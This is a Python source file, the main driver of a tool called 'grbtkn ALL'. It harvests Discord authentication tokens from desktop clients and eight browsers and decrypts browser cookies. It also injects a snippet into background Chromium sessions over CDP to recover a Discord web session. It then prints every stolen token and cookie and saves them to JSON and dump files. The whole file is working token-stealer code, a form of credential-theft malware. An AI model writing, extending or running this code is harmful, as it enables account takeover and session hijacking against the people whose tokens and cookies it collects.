from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

from browsers import extract_all_cookies
from browser_tokens import merge_web_token, scan_all_browsers
from config import load_config
from discord import extract_discord_tokens
from models import CookieRow, DiscordToken
from web_token import scan_web_tokens

VERSION = "2.0.0"
BROWSERS = [
    "Chrome", "Edge", "Brave", "Vivaldi", "Opera", "Opera GX", "Firefox", "LibreWolf",
]
LINE = "=" * 78
SUB = "-" * 78


def _print(message: str = "") -> None:
    print(message, flush=True)


def _section(title: str) -> None:
    _print()
    _print(SUB)
    _print(title)
    _print(SUB)


def _print_tokens(tokens: list[DiscordToken], heading: str) -> None:
    _section(heading)
    if not tokens:
        _print("  (none)")
        return
    for index, token in enumerate(tokens, 1):
        hint = f" [uid {token.user_hint}]" if token.user_hint else ""
        _print(f"  {index:>3}. source : {token.source}{hint}")
        _print(f"       token  : {token.token}")


def _print_cookies(cookies: list[CookieRow], *, show_all: bool) -> None:
    _section("BROWSER COOKIES")
    if not cookies:
        _print("  (none)")
        return

    locked = sum(
        1 for c in cookies
        if c.value.startswith("<encrypted:") or c.value.startswith("<decrypt-error")
    )
    counts: dict[str, int] = {}
    for cookie in cookies:
        counts[cookie.browser] = counts.get(cookie.browser, 0) + 1
    _print(f"  total: {len(cookies)}   decrypted: {len(cookies) - locked}   locked: {locked}")
    for browser, count in sorted(counts.items()):
        _print(f"    - {browser}: {count}")

    if show_all:
        _print()
        _print("  detail:")
        for cookie in cookies:
            state = ""
            if cookie.value.startswith("<encrypted:"):
                state = " [LOCKED]"
            elif cookie.value.startswith("<decrypt-error"):
                state = " [ERROR]"
            _print(
                f"    [{cookie.browser}/{cookie.profile}] {cookie.host} | "
                f"{cookie.name} = {cookie.value}{state}"
            )


def _save(
    out_dir: Path,
    local: list[DiscordToken],
    browser: list[DiscordToken],
    cookies: list[CookieRow],
) -> list[Path]:
    out_dir.mkdir(parents=True, exist_ok=True)
    all_tokens = local + browser
    written: list[Path] = []

    paths = {
        "discord_tokens.json": [t.to_dict() for t in all_tokens],
        "browser_tokens.json": [t.to_dict() for t in browser],
        "cookies.json": [c.to_dict() for c in cookies],
    }
    for name, payload in paths.items():
        path = out_dir / name
        path.write_text(
            json.dumps(payload, indent=2, ensure_ascii=False) + "\n",
            encoding="utf-8",
        )
        written.append(path)

    lines = ["Discord tokens (local + browsers)", ""]
    lines.extend(f"[{t.source}] {t.token}" for t in all_tokens)
    lines += ["", "Cookies", ""]
    lines.extend(
        f"[{c.browser}/{c.profile}] {c.host}\t{c.name}\t{c.value}\t{c.path}"
        for c in cookies
    )
    dump = out_dir / "dump_all.txt"
    dump.write_text("\n".join(lines) + "\n", encoding="utf-8")
    written.append(dump)
    return written


def run(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="grbtkn ALL - print every local token/cookie to the console",
    )
    parser.add_argument("--no-cookies", action="store_true", help="skip cookie extraction")
    parser.add_argument("--no-browser-tokens", action="store_true", help="skip browser token scan")
    parser.add_argument("--no-local-tokens", action="store_true", help="skip Discord desktop + Phoenix scan")
    parser.add_argument("--no-web-token", action="store_true", help="skip CDP browser session recovery")
    parser.add_argument("--wait", type=float, default=10.0, help="seconds to wait before injecting the web snippet (default: 10)")
    parser.add_argument("--cookies-summary", action="store_true", help="do not print every cookie")
    parser.add_argument("--no-save", action="store_true", help="console only, no output files")
    parser.add_argument("--output", "-o", help="output directory (default: ./output)")
    parser.add_argument("--verbose", "-v", action="store_true", help="debug scan messages")
    args = parser.parse_args(argv)

    cfg = load_config()
    cookie_cfg = cfg.get("cookies") if isinstance(cfg.get("cookies"), dict) else {}
    wanted = [b for b in cookie_cfg.get("browsers", BROWSERS) if b in BROWSERS] or BROWSERS
    log = (lambda m: _print(f"[.] {m}")) if args.verbose else None
    started = time.monotonic()

    _print(LINE)
    _print(f"grbtkn ALL {VERSION} - local + browsers")
    _print(LINE)

    local: list[DiscordToken] = []
    browser: list[DiscordToken] = []
    cookies: list[CookieRow] = []
    web_token: str | None = None
    web_browser: str | None = None

    if not args.no_local_tokens:
        _section("DISCORD DESKTOP + DISCORD PHOENIX")
        _print("  scanning...")
        local = extract_discord_tokens(progress=log)
        phoenix_count = sum(1 for token in local if token.source.startswith("Phoenix"))
        _print(f"  found: {len(local)} (phoenix: {phoenix_count})")

    if not args.no_browser_tokens:
        _section("DISCORD TOKENS IN BROWSERS")
        _print(f"  scanning: {', '.join(wanted)}")
        browser, _ = scan_all_browsers(wanted, log=log)
        _print(f"  found: {len(browser)}")

    if not args.no_cookies:
        _section("COOKIE EXTRACTION")
        _print(f"  scanning: {', '.join(wanted)}")
        cookies, _ = extract_all_cookies(wanted, log=log)
        _print(f"  found: {len(cookies)}")

    if not args.no_web_token:
        _section("DISCORD WEB SESSION (CDP)")
        _print("  launching Chromium browsers in background")
        _print(f"  waiting {args.wait:g}s before injection")
        seeds = [t.token for t in browser] + [t.token for t in local]
        web_token, web_browser = scan_web_tokens(
            wait_seconds=args.wait,
            log=log,
            cookies=cookies,
            seeds=seeds,
        )
        if merge_web_token(browser, web_token, web_browser):
            _print("  result: token added to browser tokens")
        elif web_token:
            _print("  result: already present for this source")
        else:
            _print("  result: (none)")

    _print_tokens(local, "RESULT - LOCAL DISCORD + DISCORD PHOENIX TOKENS")
    _print_tokens(browser, "RESULT - BROWSER DISCORD TOKENS")
    if not args.no_cookies:
        _print_cookies(cookies, show_all=not args.cookies_summary)

    total = len(local) + len(browser)
    _section("SUMMARY")
    _print(f"  Discord tokens (local+phx)  : {len(local)}")
    _print(f"  Discord tokens (browsers)   : {len(browser)}")
    _print(f"  Discord tokens (total)      : {total}")
    _print(f"  cookies                     : {len(cookies)}")
    _print(f"  duration                    : {time.monotonic() - started:.2f}s")

    if not args.no_save:
        raw = args.output or str(cfg.get("output_dir", "output"))
        out = Path(raw).expanduser()
        if not out.is_absolute():
            out = Path.cwd() / out
        written = _save(out, local, browser, cookies)
        _print(f"  files written               : {len(written)} in {out.resolve()}")

    _print()
    if getattr(sys, "frozen", False):
        try:
            input("[press enter to exit]")
        except EOFError:
            pass
    return 0


if __name__ == "__main__":
    raise SystemExit(run())
